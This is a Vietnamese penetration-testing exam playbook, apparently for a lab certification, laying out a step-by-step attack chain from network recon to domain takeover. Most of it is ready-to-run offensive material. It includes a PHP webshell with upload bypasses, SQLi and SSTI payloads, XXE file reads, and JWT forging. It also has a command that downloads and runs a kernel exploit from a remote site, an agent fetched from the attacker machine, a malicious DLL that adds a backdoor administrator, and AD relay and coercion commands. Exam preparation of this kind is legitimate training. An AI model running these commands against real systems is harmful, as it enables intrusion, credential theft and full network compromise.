# 12. PLAYBOOK TỪNG BƯỚC: TỪ 0 -> 12 FLAG

> Tài liệu này là "kịch bản thao tác" đầy đủ. Khi vào phòng thi, mở file này và làm theo thứ tự.
> Khi cần tra dấu hiệu CVE: xem `13_DAU-HIEU_NHAN-DIEN-CVE.md`.
> Khi cần tunnel SSH/Linux-AD: xem `14_TUNNEL_SSH_VA_AD.md`.
> Khi cần lệnh tool: xem `15_TOOLS_REFERENCE.md`.

## 0. Chuẩn bị 5 phút đầu

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026
./check_env.sh
mkdir -p notes flags
export IP=192.168.x.11        # đổi theo đề
```

- Ghi chú: `notes/notes.md`, flag: `flags/flags.txt`.
- Mở sẵn 4 terminal: recon, exploit, listener, notes.
- Nguyên tắc: **Recon -> Enum -> Exploit -> Post-enum -> Privesc -> Flag -> Pivot**.
- Timebox: 1 hướng quá 5-10 phút không tiến triển -> ghi chú, đổi hướng.

## 1. Phase 0 - Network map (5-10 phút)

```bash
ip a; ip route; cat /etc/resolv.conf
arp-scan -l
nmap -sn 192.168.88.0/24 -oG notes/hosts.txt
grep -E 'Up|open' notes/hosts.txt
```

**Dấu hiệu / quyết định:**
- Cùng subnet Kali = DMZ. Ghi lại tất cả host.
- Nếu chỉ thấy 1-2 host DMZ -> đó là điểm vào.
- Nếu có nhiều host -> scan toàn bộ, ưu tiên web/service trước.

## 2. Phase 1 - Recon DMZ (10-15 phút)

### 2.1 Scan cổng từng host

```bash
mkdir -p notes/scans_$IP && cd notes/scans_$IP
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp $IP
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
nmap -Pn -n -p$ports -sCV -O --version-all --script default,vuln -oA services $IP
nmap -Pn -sU --top-ports 100 -sV --version-light -oA udp $IP
```

### 2.2 Quan sát gì trong kết quả nmap?

| Thấy | Nghĩa là | Bước tiếp theo |
|---|---|---|
| `Apache/2.4.58`, `nginx`, `IIS`, `Tomcat`, `Jetty` | Web server | whatweb, curl, gobuster, CVE web |
| `OpenSSH 9.6p1 Ubuntu` | Linux SSH | thử creds/keys, hydra (timebox) |
| `vsftpd`, `ProFTPD`, `Wing FTP` | FTP | anonymous, creds, CVE |
| `Samba`, `microsoft-ds` | SMB | `nxc smb`, shares, users, relay |
| `rpcbind`, `nfs` | NFS | `showmount -e`, mount |
| `snmpd` | SNMP | `snmpwalk -v2c -c public` |
| `redis` | Redis | `redis-cli`, unauth |
| `mysql`, `mssql`, `postgresql` | DB | default creds, nxc |
| `ldap`, `kerberos`, `msrpc` | AD DC | nxc ldap, bloodhound, certipy |
| `WinRM`, `ms-wbt-server` | WinRM/RDP | nxc winrm/rdp, evil-winrm |
| `Jenkins`, `GitLab`, `TeamCity`, `Roundcube` | App | CVE tương ứng |
| Port lạ 8080/8090/8181/9000/5000 | Web/app | curl, whatweb, gobuster |

### 2.3 Web recon (không vhost/subdomain)

```bash
whatweb -a 3 http://$IP
curl -skI http://$IP
curl -sk http://$IP/robots.txt
curl -sk http://$IP/.git/HEAD
curl -sk http://$IP/.env
curl -sk http://$IP | head -100
nikto -h http://$IP -C all -o nikto.txt
gobuster dir -u http://$IP -w /usr/share/dirb/wordlists/common.txt \
  -x php,html,txt,bak,old,zip,tar,gz,js,json,xml,config,php.bak -t 30 -o gobuster.txt
ffuf -u http://$IP/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt \
  -fc 404 -t 30 -o ffuf.json
feroxbuster -u http://$IP -w /home/kali/OnThi_2026/wordlists/seclists/raft-medium-directories.txt \
  -x php,txt,bak,zip,js,json -o ferox.txt
```

**Quan sát gì trong web recon?**

1. **Header**: `Server`, `X-Powered-By`, `X-AspNet-Version`, `Set-Cookie`, `X-Generator`.
2. **HTML**: `<meta name="generator">`, title, comment, link CSS/JS, form action, hidden input, upload form.
3. **Cookie**: `PHPSESSID` (PHP), `JSESSIONID` (Java/Tomcat), `ASP.NET_SessionId`, `CraftSessionId`, `auth_token` (JWT), `_gitlab_session`, `roundcube_sessid`.
4. **Path ẩn**: `/admin`, `/backend`, `/api`, `/graphql`, `/uploads`, `/backup`, `/db`, `/blog`, `/cms`, `/manager/html`, `/script`, `/certsrv/`, `/developmentserver/metadatauploader`, `/_next/`, `/static/`, `/actuator`, `/swagger`.
5. **File nhạy cảm**: `.env`, `.git/HEAD`, `config.php`, `config.php.bak`, `wp-config.php.bak`, `db.sql`, `backup.zip`, `*.kdbx`, `*.pdf`, `Notice.txt`.
6. **JS**: endpoint ẩn, token, S3 bucket, internal URL.
7. **Lỗi**: `Whitelabel Error Page` (Spring), `Whoops` (Laravel), `Werkzeug`/`Flask`, `Django`, `Apache Tomcat`, `IIS`, `ASP.NET`, `Next.js`.
8. **Chức năng**: login, register, upload, fetch URL, ping/diagnostics, template editor, export/import, API.

**Quyết định nhanh:**

| Dấu hiệu | Hướng |
|---|---|
| WordPress (`/wp-content`, `wp-login.php`) | `wpscan -e ap,p,cb,dbe,bf,u`; `wp-config.php.bak`; plugin CVE |
| Drupal (`/sites/default/files`, `Drupal`) | droopescan, Drupalgeddon2, module CVE |
| Joomla (`/administrator`, `option=com_`) | joomscan, CVE-2023-23752, template webshell |
| Next.js (`/_next/`, `Next.js`) | CVE-2025-29927, CVE-2025-55182 |
| IIS + ASP.NET (`X-AspNet-Version`, `.aspx`) | CVE-2026-142748 NemesIIS |
| PHP + `session.upload_progress` | CVE-2026-109618 PHP2Shell |
| Tomcat (`JSESSIONID`, `/manager/html`) | default tomcat:s3cret, WAR, CVE-2025-24813 |
| Jenkins (`X-Jenkins`, `/script`) | CVE-2024-23897, script console |
| GitLab (`_gitlab_session`) | CVE-2026-85706 |
| Roundcube (`roundcube_sessid`) | CVE-2025-49113 |
| Craft CMS (`CraftSessionId`) | CVE-2025-32432 |
| TeamCity (`/login.html`, 8111) | CVE-2024-27198 |
| CrushFTP | CVE-2024-4040 |
| ServiceNow (`/login.do`) | CVE-2024-4879 |
| SAP NetWeaver (50000, `/irj/portal`) | CVE-2025-31324 |
| Upload form | đổi Content-Type, double extension, webshell |
| Fetch URL / ping | SSRF, command injection |
| XML upload | XXE |
| Template editor | SSTI/PHP eval/webshell |
| JWT cookie | decode, sửa role, weak key |
| GraphQL | introspection, hidden mutation |
| S3 URL trong source | `curl https://bucket.s3.amazonaws.com/` |

## 3. Phase 2 - Initial access DMZ (15-30 phút)

### 3.1 Nếu là CVE web đã biết

```bash
# Kiểm tra version chính xác
curl -sk http://$IP/ | grep -iE 'version|generator|powered'
searchsploit <product> <version>
nuclei -u http://$IP -tags cve -severity critical,high
# Chạy PoC tương ứng trong /home/kali/OnThi_2026/PoC/...
```

**Xác nhận:** PoC trả về marker/output lạ, shell `id`, hoặc file webshell truy cập được.
**Nếu PoC không chạy:** kiểm tra version, dependency, tham số, đường dẫn; thử PoC khác trong repo.

### 3.2 Nếu là login form

```bash
# Bypass SQLi
admin' -- -
admin' OR 1=1 -- -
' OR '1'='1' -- -
# Default creds
admin/admin, admin/password, admin/admin123, admin/123456
# Hydra timebox
timeout 300 hydra -l admin -P /home/kali/OnThi_2026/wordlists/top1k.txt \
  http://$IP/login.php -s 80 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid" -t 10 -f -V
```

**Dấu hiệu SQLi:** lỗi SQL, thay đổi status/length, login thành công với `admin' -- -`.
**Sau login admin:** tìm template editor, plugin upload, backup, diagnostics, command injection, file manager, export.

### 3.3 Nếu có upload

```bash
# Tạo webshell
cat > shell.php <<'EOF'
<?php system($_GET['cmd']); ?>
EOF
# Upload với Content-Type image/jpeg; thử tên: shell.php, shell.phtml, shell.phar, shell.php.jpg
curl -sk -F "file=@shell.php;type=image/jpeg;filename=shell.php" http://$IP/upload.php
# Truy cập
curl -sk "http://$IP/uploads/shell.php?cmd=id"
```

**Dấu hiệu:** response upload thành công, file xuất hiện ở `/uploads`, `/files`, `/images`, `/assets`.
**Bypass:** `Content-Type: image/jpeg`, `GIF89a;` + PHP, double extension, `.htaccess`, ZIP + zip-slip.

### 3.4 Nếu có fetch URL / SSRF

```bash
curl -sk "http://$IP/fetch?url=http://127.0.0.1:80/"
curl -sk "http://$IP/fetch?url=file:///etc/passwd"
curl -sk "http://$IP/fetch?url=http://localhost:8090/"
# Đọc JS tìm endpoint nội bộ
curl -sk http://$IP/static/app.js | grep -oE '/[a-zA-Z0-9_./?=&-]+' | sort -u
```

**Dấu hiệu:** response chứa nội dung trang nội bộ, `config/portal.ini`, `file:///etc/passwd`.
**Khai thác:** đọc config -> creds admin -> diagnostics/ping -> command injection (`127.0.0.1 | id`).

### 3.5 Nếu có template/SSTI

```text
{{7*7}}
{{config}}
${"freemarker.template.utility.Execute"?new()("id")}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

**Dấu hiệu:** `49` thay vì `{{7*7}}`, lỗi template, output lệnh.
**Khai thác:** RCE -> reverse shell -> post-enum.

### 3.6 Nếu có XML upload

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

**Dấu hiệu:** response chứa nội dung file, lỗi parser XML.
**Khai thác:** đọc config, JWT key, `/etc/passwd` -> creds.

### 3.7 Nếu có JWT

```bash
# Decode header/payload
echo '<JWT>' | cut -d. -f1 | base64 -d 2>/dev/null
echo '<JWT>' | cut -d. -f2 | base64 -d 2>/dev/null
# Sửa role -> admin, ký lại nếu có key (từ XXE/LFI/config)
python3 -c 'import jwt; print(jwt.encode({"role":"admin","user":"admin"},"<KEY>",algorithm="HS256"))'
```

**Dấu hiệu:** cookie `auth_token` dạng 3 phần, payload có `role`.
**Khai thác:** sửa role, `alg:none`, crack key yếu.

### 3.8 Nếu có GraphQL

```json
{"query":"{__schema{types{name fields{name}}}}"}
{"query":"{__schema{mutationType{fields{name}}}}"}
```

**Dấu hiệu:** `/graphql` trả JSON, introspection bật, mutation ẩn (`hiddenRoleSync`).
**Khai thác:** mutation -> admin -> upload bypass -> RCE.

### 3.9 Nếu có S3 bucket

```bash
curl -s "https://BUCKET.s3.amazonaws.com/"
curl -s "https://BUCKET.s3.amazonaws.com/.env"
curl -s "https://BUCKET.s3.amazonaws.com/Notice.txt"
```

**Dấu hiệu:** XML listing, file `.env`, `Notice.txt`, credentials.
**Khai thác:** creds -> SSH/DB/internal.

### 3.10 Nếu có creds từ recon

```bash
nxc ssh $IP -u user -p pass
nxc smb $IP -u user -p pass
nxc winrm $IP -u user -p pass
nxc ftp $IP -u user -p pass
nxc mysql $IP -u user -p pass
ssh user@$IP
```

**Dấu hiệu:** `Pwn3d!`, shell, `id` thành công.
**Luôn thử lại creds trên mọi dịch vụ và mọi máy.**

## 4. Phase 3 - Linux post-enum & privesc (15-30 phút)

```bash
id; whoami; hostname; uname -a; cat /etc/os-release
sudo -l; sudo -V 2>/dev/null | head -3
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
ps aux; ss -tunap; ip a; ip route
cat /home/*/.bash_history 2>/dev/null
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' \) 2>/dev/null
```

**Cây quyết định privesc:**

| Thấy | Làm gì |
|---|---|
| `sudo -l` NOPASSWD với tar/find/vim/nano/python/... | GTFOBins (mục 3 của `03_LINUX_PRIVESC.md`) |
| SUID bash/find/tar/vim/python/... | `bash -p`, `find . -exec /bin/sh -p \; -quit`, ... |
| Capabilities: `cap_setuid`, `cap_dac_override`, `cap_dac_read_search`, `cap_chown` | Python/gawk/tar exploit |
| Cron script writable / wildcard | Chèn lệnh, PATH hijack, tar wildcard |
| Kernel 2017-2026 | CopyFail -> DirtyFrag -> Fragnesia -> DirtyClone |
| Kernel 5.14-6.6 | CVE-2024-1086 |
| `sudo -V` 1.9.14-1.9.17 | CVE-2025-32463 `sudo-chwoot.sh` |
| `pkexec --version` <= 0.120 | PwnKit |
| Creds trong config/history/backup | `su`, `ssh`, `sudo -u` |
| NFS `no_root_squash` | SUID bash trên share |
| Docker/LXD group | Mount host / lxc privesc |
| `/etc/passwd` writable | Thêm user root |

**Kernel PoC nhanh:**

```bash
# CopyFail
curl -fsSL https://copy.fail/exp -o /tmp/copyfail.py && python3 /tmp/copyfail.py /usr/bin/su && su
# DirtyFrag
# git clone https://github.com/V4bel/dirtyfrag && cd dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp
# Fragnesia
# python3 /home/kali/OnThi_2026/PoC/CVE-2026-46300/CVE-2026-46300.py
# DirtyClone
# gcc -O2 -o /tmp/dc /home/kali/OnThi_2026/PoC/CVE-2026-43503/CVE-2026-43503.c && /tmp/dc
# CVE-2024-1086
# git clone https://github.com/Notselwyn/CVE-2024-1086 && cd CVE-2024-1086 && make && ./exploit
# sudo chroot
# /home/kali/OnThi_2026/PoC/CVE-2025-32463-sudo-chwoot/sudo-chwoot.sh
```

**Sau khi root:** `cat /root/proof.txt`, `id`, `hostname`, `ip a` -> chụp ảnh.

## 5. Phase 4 - Root recon & pivot 1 (10-15 phút)

```bash
ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
cat /proc/net/arp; ss -tunap
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.kdbx' -o -name '*.env' 2>/dev/null
grep -RInE 'pass(word)?|secret|token|api[_-]?key' /opt /var/www /home /etc 2>/dev/null | head -100
```

**Dấu hiệu có subnet mới:** `ip route` có route không phải default, `ip a` có NIC thứ 2, ARP có host lạ.

**Dựng Ligolo (khuyến nghị):**

```bash
# Kali
source /home/kali/OnThi_2026/env.sh
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Pivot (Linux)
wget http://<KALI>:8000/agent-linux -O /tmp/agent && chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trong Ligolo: session -> 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo
```

**Nếu không dùng Ligolo:** xem `14_TUNNEL_SSH_VA_AD.md` (SSH -D, Chisel, sshuttle, socat).

**Scan nội bộ:**

```bash
nmap -sn 10.10.10.0/24 -oG notes/internal_hosts.txt
nmap -Pn -n -p- --min-rate 3000 -T4 10.10.10.20 -oA notes/int_10.10.10.20
```

## 6. Phase 5 - Internal Linux 2/3 (30-45 phút/máy)

Lặp lại Phase 1-4 cho từng máy nội bộ. Tập trung thêm:

```bash
# Tìm creds Windows/AD
grep -RInE 'domain|pass|user|smb|ldap' /etc /opt /var/www /home 2>/dev/null | head -100
find / -iname '*.kdbx' -o -iname '*.rdp' -o -iname '*vnc*' -o -iname '*unattend*' 2>/dev/null
cat /etc/krb5.conf /etc/samba/smb.conf 2>/dev/null
hostname -f; realm list 2>/dev/null; klist 2>/dev/null
```

**Dấu hiệu máy domain-joined:** `/etc/krb5.conf`, `realm list` có domain, `hostname -f` có domain, SMB shares có `sysvol`, DNS trỏ DC.
**Nếu có `/etc/krb5.keytab`:** có thể dùng keytab để lấy ccache; dùng `kinit`/`impacket` hoặc copy keytab.

## 7. Phase 6 - Windows workstation (45-60 phút)

### 7.1 Truy cập

```bash
# Qua tunnel/proxychains nếu cần
nxc winrm <WIN_IP> -u <USER> -p <PASS>
nxc rdp <WIN_IP> -u <USER> -p <PASS>
evil-winrm -i <WIN_IP> -u <USER> -p <PASS>
evil-winrm -i <WIN_IP> -u <USER> -H <NTHASH>
xfreerdp3 /v:<WIN_IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
```

### 7.2 Enum

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ipconfig /all
net user
net localgroup administrators
cmdkey /list
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

```powershell
powershell -ep bypass -nop
Get-CimInstance Win32_Service | Select Name,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
```

### 7.3 Cây quyết định privesc Windows

| Thấy | Làm gì |
|---|---|
| `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | GodPotato/PrintSpoofer/SigmaPotato -> SYSTEM |
| Service unquoted path | Ghi exe vào thư mục cha, restart service |
| Service ACL yếu (`accesschk`) | `sc config binPath=...`, restart |
| Binary/folder ACL yếu (`icacls`) | Thay binary, restart |
| DLL thiếu/writable dir | DLL hijack: compile DLL, đặt đúng chỗ, restart |
| `AlwaysInstallElevated=1` | msfvenom msi -> msiexec |
| Scheduled task writable | Sửa script/exe |
| Creds trong `unattend.xml`, PS history, config | `runas`/evil-winrm/psexec |
| Build Windows 10/11 mới | RoguePlanet, Dark Elevator, TrustedHive, afd.sys |
| Build Server 2019/2022/2025 | CLFS, ALPC, DWM, ... |

### 7.4 DLL hijacking step-by-step

1. Tìm service/app chạy SYSTEM/Admin và thư mục writable:
   ```cmd
   sc qc <SVC>
   icacls "C:\Program Files\<App>"
   ```
2. Tìm DLL thiếu: `procmon` filter `Result is NAME NOT FOUND`, `Path ends with .dll`; hoặc `winPEAS`, `Seatbelt`, `DLLHijackHunter`.
3. Xem export DLL gốc (nếu cần): `x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"`.
4. Compile DLL:
   ```bash
   cat > evil.c <<'EOF'
   #include <windows.h>
   BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
     if (r == DLL_PROCESS_ATTACH) WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
     return TRUE;
   }
   EOF
   x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
   ```
5. Upload DLL vào thư mục service/app (qua evil-winrm `upload` hoặc `certutil`).
6. Restart service (`sc stop/start`, `Restart-Service`) hoặc trigger app.
7. Kiểm tra `net localgroup administrators` / shell SYSTEM.

## 8. Phase 7 - Pivot 2 & AD (60-90 phút)

### 8.1 Tunnel tới AD

```bash
# Ligolo session 2 (nếu AD subnet mới)
# Trên pivot 2: agent -> session 2 -> ifconfig -> start
sudo ip route add 10.10.20.0/24 dev ligolo

# Hoặc SSH chain (nếu có SSH)
ssh -D 1080 -N -f user@pivot1
ssh -o ProxyCommand="ssh -W %h:%p user@pivot1" -D 1081 -N -f user@pivot2
# proxychains: socks5 127.0.0.1 1080; socks5 127.0.0.1 1081
```

### 8.2 DNS + Kerberos

```bash
# Thêm DC vào hosts nếu cần
echo "<DC_IP> dc.<DOMAIN> <DOMAIN>" | sudo tee -a /etc/hosts
# Đồng bộ giờ
sudo ntpdate <DC_IP> 2>/dev/null || sudo rdate -n <DC_IP>
date -u
```

### 8.3 AD enum

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

### 8.4 Cây quyết định AD

| Thấy | Làm gì |
|---|---|
| `certipy find` báo ESC1 | Request cert với UPN admin -> `certipy auth` -> hash/TGT |
| `/certsrv/` mở, ESC8 | `ntlmrelayx --adcs --template DomainController` + coerce DC -> cert -> `certipy auth` -> DCSync |
| ESC17 (2026) | Request SAN theo hướng dẫn certipy/SpecterOps |
| Server 2025 + badsuccessor vulnerable | Tạo dMSA + link Administrator -> TGT -> DA |
| ADCS + unpatched 7/2026 | Certighost: `certighost.py` -> DC pfx -> `certipy auth` |
| LDAP signing bật + chưa patch 10/2026 | LDAP Switcheroo: `CVE-2026-70229.py` + coerce |
| SMB signing off + tạo được DNS | NTLM Reflection CVE-2025-33073 |
| Coerce được DC | Relay tới ADCS/SMB/LDAP tùy điều kiện |
| ACL: GenericAll/WriteDACL/ForceChangePassword | BloodHound -> `impacket-dacledit/owneredit/changepasswd` |
| RBCD (MAQ > 0) | `impacket-addcomputer` + `impacket-rbcd` + `getST` |
| Có DA/replication rights | `impacket-secretsdump -just-dc` |
| Kerberoast/AS-REP | Crack hash -> creds -> WinRM/RDP/DA |

### 8.5 Flag AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
type C:\Users\Administrator\Desktop\proof.txt
```

## 9. Phase 8 - Flags, bằng chứng, báo cáo

```bash
# Linux
whoami; id; hostname; ip a; cat /home/<user>/local.txt; cat /root/proof.txt
# Windows
whoami /all; hostname; ipconfig /all; type C:\Users\<user>\Desktop\local.txt; type C:\Users\Administrator\Desktop\proof.txt
```

- Lưu flag vào `flags/flags.txt`.
- Chụp ảnh theo thứ tự; ghi rõ đường dẫn.
- Điền báo cáo theo `00_CHIEN-LUOC-VA-BAO-CAO.md` / `Mau_Bao_Cao_Thi_2026.docx`.

## 10. Timebox & fallback

| Tình huống | Xử lý |
|---|---|
| Web không có CVE rõ | Kiểm tra backup/config/JS/S3; thử default creds; thử SQLi/LFI/upload |
| Brute quá 5 phút | Dừng, thử creds khác/default/credential reuse |
| Kernel PoC fail | Thử PoC khác; kiểm tra `uname -r`, userns; dùng misconfig |
| Windows không có SeImpersonate | Kiểm tra service/DLL/ACL/credentials/kernel |
| AD không có ADCS | BloodHound ACL, Kerberoast, RBCD, BadSuccessor, NTLM reflection |
| Không qua được pivot 2 | Dùng SSH chain/Chisel/socat; kiểm tra route/DNS/firewall |
| Hết thời gian 1 máy | Ghi chú, chuyển máy khác; quay lại sau |

## 11. Checklist cuối mỗi máy

- [ ] Flag user + flag root/SYSTEM.
- [ ] `ip a`/`ipconfig` đã lưu.
- [ ] Credentials đã thử lại trên mọi dịch vụ.
- [ ] Subnet mới đã scan.
- [ ] Screenshot đã chụp.
- [ ] Báo cáo đã ghi.
